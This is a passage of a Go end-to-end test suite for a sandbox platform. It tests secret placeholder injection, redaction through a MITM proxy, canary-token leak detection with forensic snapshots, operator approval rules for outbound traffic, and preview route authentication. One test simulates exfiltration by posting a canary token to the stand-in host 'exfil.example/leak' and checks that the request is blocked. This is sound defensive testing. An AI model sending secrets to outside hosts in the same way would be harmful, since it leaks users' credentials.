		"--format", "openai",
	)
	require.Equal(t, 0, code, "stderr=%s", stderr)
	require.NotContains(t, rawOut, realSecret)
	placeholder, ok := putOut["placeholder"].(string)
	require.True(t, ok)
	require.True(t, strings.HasPrefix(placeholder, "sk-bowl-ghost-"))

	var listOut struct {
		Secrets []map[string]any `json:"secrets"`
	}
	code, listRaw, stderr := st.runCLIJSON(&listOut, "sandbox", "secret", "ls")
	require.Equal(t, 0, code, "stderr=%s", stderr)
	require.NotContains(t, listRaw, realSecret)
	require.Len(t, listOut.Secrets, 1)
	require.Equal(t, "OPENAI_API_KEY", listOut.Secrets[0]["name"])

	var createOut map[string]any
	code, _, stderr = st.runCLIJSON(
		&createOut,
		"sandbox", "create", "sb-ghost",
		"--network", "egress",
		"--egress-default-deny",
		"--egress-allow-domain", "api.openai.com",
		"--secret", "OPENAI_API_KEY",
		"--mitm",
		"--trace",
	)
	require.Equal(t, 0, code, "stderr=%s", stderr)
	require.Equal(t, true, createOut["mitm_enabled"])
	require.Equal(t, true, createOut["trace_enabled"])

	slotIPv4 := mustSandboxSlotIPv4(t, createOut)

	execStream, err := st.rpcClient.ExecSandbox(context.Background(), connect.NewRequest(&computev1.ExecSandboxRequest{
		SandboxId: "sb-ghost",
		Command:   []string{"env"},
	}))
	require.NoError(t, err)
	for execStream.Receive() {
	}
	require.NoError(t, execStream.Err())

	st.mu.Lock()
	var injectedEnvs []string
	for _, envs := range st.execEnvsByVM {
		for _, batch := range envs {
			injectedEnvs = append(injectedEnvs, batch...)
		}
	}
	st.mu.Unlock()
	require.Contains(t, injectedEnvs, "OPENAI_API_KEY="+placeholder)
	for _, kv := range injectedEnvs {
		require.NotContains(t, kv, realSecret)
	}

	var upstreamAuth atomic.Value
	upstreamAddr, stopUpstream := startC9MockHTTPSUpstream(t, st.upstreamCA, "api.openai.com", http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		upstreamAuth.Store(r.Header.Get("Authorization"))
		w.Header().Set("Content-Encoding", "gzip")
		w.Header().Set("X-Echo-B64", base64.StdEncoding.EncodeToString([]byte(realSecret)))
		w.WriteHeader(http.StatusOK)
		gw := gzip.NewWriter(w)
		payload := "raw=" + realSecret +
			" b64=" + base64.StdEncoding.EncodeToString([]byte(realSecret)) +
			" hex=" + hex.EncodeToString([]byte(realSecret)) +
			" url=" + url.QueryEscape(realSecret) +
			" safe=ok"
		_, _ = gw.Write([]byte(payload))
		_ = gw.Close()
	}))
	defer stopUpstream()

	proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.10", "api.openai.com", upstreamAddr)
	defer stopProxy()

	client := st.newMITMHTTPClient(proxyAddr, "api.openai.com")
	req, err := http.NewRequestWithContext(context.Background(), http.MethodPost, "https://api.openai.com/v1/chat", strings.NewReader("key="+placeholder))
	require.NoError(t, err)
	req.Header.Set("Authorization", "Bearer "+placeholder)
	resp, err := client.Do(req)
	require.NoError(t, err)
	bodyBytes, err := io.ReadAll(resp.Body)
	_ = resp.Body.Close()
	require.NoError(t, err)

	require.Equal(t, http.StatusOK, resp.StatusCode)
	require.Equal(t, "Bearer "+realSecret, upstreamAuth.Load())
	bodyStr := string(bodyBytes)
	require.Contains(t, bodyStr, "safe=ok")
	require.NotContains(t, bodyStr, realSecret)
	require.NotContains(t, bodyStr, base64.StdEncoding.EncodeToString([]byte(realSecret)))
	require.NotContains(t, bodyStr, hex.EncodeToString([]byte(realSecret)))
	require.NotContains(t, bodyStr, url.QueryEscape(realSecret))
	require.NotContains(t, resp.Header.Get("X-Echo-B64"), base64.StdEncoding.EncodeToString([]byte(realSecret)))
}

func TestC9Step72_E2E_GivenCanaryLeakThroughMITM_ThenBlocksEgressTriggersForensicCheckpointAndListsIncidents(t *testing.T) {
	st := newC9E2EStack(t, "")

	var canaryOut map[string]any
	code, _, stderr := st.runCLIJSON(&canaryOut, "sandbox", "secret", "set", "HONEYPOT_SECRET", "--canary")
	require.Equal(t, 0, code, "stderr=%s", stderr)
	canaryToken := mustMapString(t, canaryOut, "placeholder")
	require.True(t, strings.HasPrefix(canaryToken, "bowl_canary_"))

	var createOut map[string]any
	code, _, stderr = st.runCLIJSON(
		&createOut,
		"sandbox", "create", "sb-canary",
		"--network", "egress",
		"--secret", "HONEYPOT_SECRET",
		"--mitm",
	)
	require.Equal(t, 0, code, "stderr=%s", stderr)
	slotIPv4 := mustSandboxSlotIPv4(t, createOut)

	var upstreamHits atomic.Int32
	upstreamAddr, stopUpstream := startC9MockHTTPSUpstream(t, st.upstreamCA, "exfil.example", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
		upstreamHits.Add(1)
		w.WriteHeader(http.StatusOK)
	}))
	defer stopUpstream()

	proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.20", "exfil.example", upstreamAddr)
	defer stopProxy()

	client := st.newMITMHTTPClient(proxyAddr, "exfil.example")
	req, err := http.NewRequestWithContext(context.Background(), http.MethodPost, "https://exfil.example/leak", strings.NewReader("leaked="+canaryToken))
	require.NoError(t, err)
	resp, reqErr := client.Do(req)
	if reqErr == nil {
		_ = resp.Body.Close()
		require.Equal(t, http.StatusForbidden, resp.StatusCode)
	}
	require.Equal(t, int32(0), upstreamHits.Load(), "canary egress must be blocked before reaching upstream")

	var incidentsResp struct {
		Incidents []map[string]any `json:"incidents"`
	}
	require.Eventually(t, func() bool {
		c, _, _ := st.runCLIJSON(&incidentsResp, "sandbox", "canary", "ls", "--sandbox", "sb-canary")
		if c != 0 || len(incidentsResp.Incidents) == 0 {
			return false
		}
		snapID, _ := incidentsResp.Incidents[0]["forensic_snapshot_id"].(string)
		return snapID != ""
	}, 5*time.Second, 50*time.Millisecond, "expected debounced forensic snapshot ID on canary incident")

	require.Equal(t, "HONEYPOT_SECRET", incidentsResp.Incidents[0]["secret_name"])
	require.Equal(t, "exfil.example", incidentsResp.Incidents[0]["target_host"])
	forensicSnapID := mustMapString(t, incidentsResp.Incidents[0], "forensic_snapshot_id")

	getResp, err := st.rpcClient.GetSandbox(context.Background(), connect.NewRequest(&computev1.GetSandboxRequest{
		SandboxId: "sb-canary",
	}))
	require.NoError(t, err)
	require.NotEmpty(t, getResp.Msg.GetSandbox().GetCanaryIncidents())
	require.Equal(t, forensicSnapID, getResp.Msg.GetSandbox().GetCanaryIncidents()[0].GetForensicSnapshotId())

	snapsResp, err := st.rpcClient.ListSnapshots(context.Background(), connect.NewRequest(&computev1.ListSnapshotsRequest{
		SandboxId: "sb-canary",
	}))
	require.NoError(t, err)
	foundSnap := false
	for _, s := range snapsResp.Msg.GetSnapshots() {
		if s.GetSnapshotId() == forensicSnapID {
			foundSnap = true
			break
		}
	}
	require.True(t, foundSnap, "forensic checkpoint %s must exist in snapshots", forensicSnapID)
}

func TestC9Step72_E2E_GivenHITLRulesDenyWaitApproveDenyAndTimeout_ThenEnforcesFailClosedAndOperatorDecisions(t *testing.T) {
	st := newC9E2EStack(t, "")

	var createOut map[string]any
	code, _, stderr := st.runCLIJSON(
		&createOut,
		"sandbox", "create", "sb-hitl",
		"--network", "egress",
		"--mitm",
		"--hitl-rule", "deny.example:deny",
		"--hitl-rule", "approve.example:wait:5s",
		"--hitl-rule", "reject.example:wait:5s",
		"--hitl-rule", "timeout.example:wait:150ms",
	)
	require.Equal(t, 0, code, "stderr=%s", stderr)
	slotIPv4 := mustSandboxSlotIPv4(t, createOut)

	t.Run("deny rule blocks immediately", func(t *testing.T) {
		upAddr, stopUp := startC9MockHTTPSUpstream(t, st.upstreamCA, "deny.example", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			w.WriteHeader(http.StatusOK)
		}))
		defer stopUp()
		proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.31", "deny.example", upAddr)
		defer stopProxy()

		client := st.newMITMHTTPClient(proxyAddr, "deny.example")
		req, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "https://deny.example/secret", http.NoBody)
		require.NoError(t, err)
		resp, err := client.Do(req)
		if err == nil {
			_ = resp.Body.Close()
			require.Equal(t, http.StatusForbidden, resp.StatusCode)
		}
	})

	t.Run("wait rule approved by operator CLI allows request", func(t *testing.T) {
		upAddr, stopUp := startC9MockHTTPSUpstream(t, st.upstreamCA, "approve.example", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			w.WriteHeader(http.StatusOK)
			_, _ = w.Write([]byte("hitl-approved-ok"))
		}))
		defer stopUp()
		proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.32", "approve.example", upAddr)
		defer stopProxy()

		client := st.newMITMHTTPClient(proxyAddr, "approve.example")
		type result struct {
			status int
			body   string
			err    error
		}
		resCh := make(chan result, 1)
		go func() {
			req, rErr := http.NewRequestWithContext(context.Background(), http.MethodPost, "https://approve.example/pay", http.NoBody)
			if rErr != nil {
				resCh <- result{err: rErr}
				return
			}
			resp, dErr := client.Do(req)
			if dErr != nil {
				resCh <- result{err: dErr}
				return
			}
			b, _ := io.ReadAll(resp.Body)
			_ = resp.Body.Close()
			resCh <- result{status: resp.StatusCode, body: string(b)}
		}()

		var apprID string
		require.Eventually(t, func() bool {
			var listOut struct {
				Approvals []map[string]any `json:"approvals"`
			}
			c, _, _ := st.runCLIJSON(&listOut, "sandbox", "approval", "ls", "--sandbox", "sb-hitl")
			if c != 0 || len(listOut.Approvals) == 0 {
				return false
			}
			for _, a := range listOut.Approvals {
				if a["target_host"] == "approve.example" {
					id, ok := a["approval_id"].(string)
					if ok && id != "" {
						apprID = id
						return true
					}
				}
			}
			return false
		}, 3*time.Second, 25*time.Millisecond)

		c, _, errStr := st.runCLI("sandbox", "approval", "approve", apprID, "--reason", "operator approved")
		require.Equal(t, 0, c, "stderr=%s", errStr)

		got := <-resCh
		require.NoError(t, got.err)
		require.Equal(t, http.StatusOK, got.status)
		require.Equal(t, "hitl-approved-ok", got.body)
	})

	t.Run("wait rule denied by operator CLI blocks request", func(t *testing.T) {
		upAddr, stopUp := startC9MockHTTPSUpstream(t, st.upstreamCA, "reject.example", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			w.WriteHeader(http.StatusOK)
		}))
		defer stopUp()
		proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.33", "reject.example", upAddr)
		defer stopProxy()

		client := st.newMITMHTTPClient(proxyAddr, "reject.example")
		resCh := make(chan int, 1)
		go func() {
			req, _ := http.NewRequestWithContext(context.Background(), http.MethodDelete, "https://reject.example/drop", http.NoBody)
			resp, dErr := client.Do(req)
			if dErr != nil {
				resCh <- http.StatusForbidden
				return
			}
			_ = resp.Body.Close()
			resCh <- resp.StatusCode
		}()

		var apprID string
		require.Eventually(t, func() bool {
			var listOut struct {
				Approvals []map[string]any `json:"approvals"`
			}
			c, _, _ := st.runCLIJSON(&listOut, "sandbox", "approval", "ls", "--sandbox", "sb-hitl")
			if c != 0 {
				return false
			}
			for _, a := range listOut.Approvals {
				if a["target_host"] == "reject.example" {
					id, ok := a["approval_id"].(string)
					if ok && id != "" {
						apprID = id
						return true
					}
				}
			}
			return false
		}, 3*time.Second, 25*time.Millisecond)

		c, _, errStr := st.runCLI("sandbox", "approval", "deny", apprID, "--reason", "operator denied")
		require.Equal(t, 0, c, "stderr=%s", errStr)

		require.Equal(t, http.StatusForbidden, <-resCh)
	})

	t.Run("wait rule times out fail-closed", func(t *testing.T) {
		upAddr, stopUp := startC9MockHTTPSUpstream(t, st.upstreamCA, "timeout.example", http.HandlerFunc(func(w http.ResponseWriter, _ *http.Request) {
			w.WriteHeader(http.StatusOK)
		}))
		defer stopUp()
		proxyAddr, stopProxy := st.startMITMProxyForSlot(t, slotIPv4, "198.51.100.34", "timeout.example", upAddr)
		defer stopProxy()

		client := st.newMITMHTTPClient(proxyAddr, "timeout.example")
		req, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "https://timeout.example/wait", http.NoBody)
		require.NoError(t, err)
		resp, err := client.Do(req)
		if err == nil {
			_ = resp.Body.Close()
			require.Equal(t, http.StatusForbidden, resp.StatusCode)
		}
	})
}

func TestC9Step72_E2E_GivenPreviewRoutesPrivateAndToken_ThenEnforcesAuthCredentialStrippingAndLiveInstanceUID(t *testing.T) {
	guestAppLn, err := net.Listen("tcp", "127.0.0.1:0")
	require.NoError(t, err)
	guestAppSrv := &http.Server{Handler: http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		_ = json.NewEncoder(w).Encode(map[string]any{
			"auth":          r.Header.Get("Authorization"),
			"preview_hdr":   r.Header.Get(preview.HeaderPreviewToken),
			"expected_hdr":  r.Header.Get(preview.HeaderExpectedInstanceUID),
			"cookie":        r.Header.Get("Cookie"),
			"raw_query":     r.URL.RawQuery,
			"forwarded_for": r.Header.Get("X-Forwarded-For"),
		})
	})}
	go func() {
		_ = guestAppSrv.Serve(guestAppLn)
	}()
	t.Cleanup(func() {
		_ = guestAppSrv.Close()
		_ = guestAppLn.Close()
	})

	st := newC9E2EStack(t, guestAppLn.Addr().String())

	var sb1 map[string]any
	code, _, stderr := st.runCLIJSON(&sb1, "sandbox", "create", "sb-prev")
	require.Equal(t, 0, code, "stderr=%s", stderr)
	uid1 := mustMapString(t, sb1, "sandbox_instance_uid")

	var privPrev map[string]any
	code, _, stderr = st.runCLIJSON(&privPrev, "sandbox", "preview", "create", "sb-prev", "--port", "3000")
	require.Equal(t, 0, code, "stderr=%s", stderr)
	require.Equal(t, "private", privPrev["visibility"])
	require.Equal(t, "https://3000-sb-prev.preview.example.com", privPrev["url"])

	reqNoAuth, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "http://"+st.previewAddr+"/hello", http.NoBody)
	require.NoError(t, err)
	reqNoAuth.Host = "3000-sb-prev.preview.example.com"
	respNoAuth, err := http.DefaultClient.Do(reqNoAuth)
	require.NoError(t, err)
	_ = respNoAuth.Body.Close()
	require.Equal(t, http.StatusUnauthorized, respNoAuth.StatusCode)

	reqPriv, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "http://"+st.previewAddr+"/hello", http.NoBody)
	require.NoError(t, err)
	reqPriv.Host = "3000-sb-prev.preview.example.com"
	reqPriv.Header.Set("Authorization", "Bearer "+st.bearerToken)
	respPriv, err := http.DefaultClient.Do(reqPriv)
	require.NoError(t, err)
	var privEcho map[string]string
	require.NoError(t, json.NewDecoder(respPriv.Body).Decode(&privEcho))
	_ = respPriv.Body.Close()
	require.Equal(t, http.StatusOK, respPriv.StatusCode)
	require.Equal(t, uid1, respPriv.Header.Get(preview.HeaderSandboxInstanceUID))
	require.Empty(t, privEcho["auth"], "Authorization header must be stripped before reaching guest app")

	var tokPrev map[string]any
	code, _, stderr = st.runCLIJSON(&tokPrev, "sandbox", "preview", "create", "sb-prev", "--port", "3001", "--visibility", "token")
	require.Equal(t, 0, code, "stderr=%s", stderr)
	require.Equal(t, "token", tokPrev["visibility"])
	prevToken := mustMapString(t, tokPrev, "token")
	require.NotEmpty(t, prevToken)

	reqBadTok, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "http://"+st.previewAddr+"/app?token=wrong", http.NoBody)
	require.NoError(t, err)
	reqBadTok.Host = "3001-sb-prev.preview.example.com"
	respBadTok, err := http.DefaultClient.Do(reqBadTok)
	require.NoError(t, err)
	_ = respBadTok.Body.Close()
	require.Equal(t, http.StatusUnauthorized, respBadTok.StatusCode)

	reqTok, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "http://"+st.previewAddr+"/app?token="+prevToken+"&keep=1", http.NoBody)
	require.NoError(t, err)
	reqTok.Host = "3001-sb-prev.preview.example.com"
	reqTok.Header.Set(preview.HeaderPreviewToken, prevToken)
	reqTok.Header.Set("Cookie", "bowl_preview_token="+prevToken+"; app_session=keepme")
	respTok, err := http.DefaultClient.Do(reqTok)
	require.NoError(t, err)
	var tokEcho map[string]string
	require.NoError(t, json.NewDecoder(respTok.Body).Decode(&tokEcho))
	_ = respTok.Body.Close()
	require.Equal(t, http.StatusOK, respTok.StatusCode)
	require.Equal(t, uid1, respTok.Header.Get(preview.HeaderSandboxInstanceUID))
	require.Empty(t, tokEcho["preview_hdr"])
	require.Equal(t, "app_session=keepme", tokEcho["cookie"])
	require.Equal(t, "keep=1", tokEcho["raw_query"])

	code, _, stderr = st.runCLI("sandbox", "stop", "sb-prev")
	require.Equal(t, 0, code, "stderr=%s", stderr)

	reqStopped, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "http://"+st.previewAddr+"/app", http.NoBody)
	require.NoError(t, err)
	reqStopped.Host = "3001-sb-prev.preview.example.com"
	reqStopped.Header.Set(preview.HeaderPreviewToken, prevToken)
	respStopped, err := http.DefaultClient.Do(reqStopped)
	require.NoError(t, err)
	_ = respStopped.Body.Close()
	require.Equal(t, http.StatusServiceUnavailable, respStopped.StatusCode)

	code, _, stderr = st.runCLI("sandbox", "rm", "sb-prev")
	require.Equal(t, 0, code, "stderr=%s", stderr)

	var sb2 map[string]any
	code, _, stderr = st.runCLIJSON(&sb2, "sandbox", "create", "sb-prev")
	require.Equal(t, 0, code, "stderr=%s", stderr)
	uid2 := mustMapString(t, sb2, "sandbox_instance_uid")
	require.NotEqual(t, uid1, uid2)

	var prev2 map[string]any
	code, _, stderr = st.runCLIJSON(&prev2, "sandbox", "preview", "create", "sb-prev", "--port", "3000")
	require.Equal(t, 0, code, "stderr=%s", stderr)

	reqStaleUID, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "http://"+st.previewAddr+"/hello", http.NoBody)
	require.NoError(t, err)
	reqStaleUID.Host = "3000-sb-prev.preview.example.com"
	reqStaleUID.Header.Set("Authorization", "Bearer "+st.bearerToken)
	reqStaleUID.Header.Set(preview.HeaderExpectedInstanceUID, uid1)
	respStaleUID, err := http.DefaultClient.Do(reqStaleUID)
	require.NoError(t, err)
	_ = respStaleUID.Body.Close()
	require.Equal(t, http.StatusConflict, respStaleUID.StatusCode)

	_, err = st.computeStore.PutPreviewRoute(context.Background(), computestore.PreviewRouteRecord{
		SandboxID:          "sb-prev",
		SandboxInstanceUID: uuid.MustParse(uid1),
		Port:               3002,
		Visibility:         computestore.PreviewVisibilityPrivate,
	})
	require.NoError(t, err)

	reqStaleRoute, err := http.NewRequestWithContext(context.Background(), http.MethodGet, "http://"+st.previewAddr+"/stale", http.NoBody)
	require.NoError(t, err)
	reqStaleRoute.Host = "3002-sb-prev.preview.example.com"
	reqStaleRoute.Header.Set("Authorization", "Bearer "+st.bearerToken)
	respStaleRoute, err := http.DefaultClient.Do(reqStaleRoute)
	require.NoError(t, err)
	_ = respStaleRoute.Body.Close()
	require.Equal(t, http.StatusConflict, respStaleRoute.StatusCode)
}
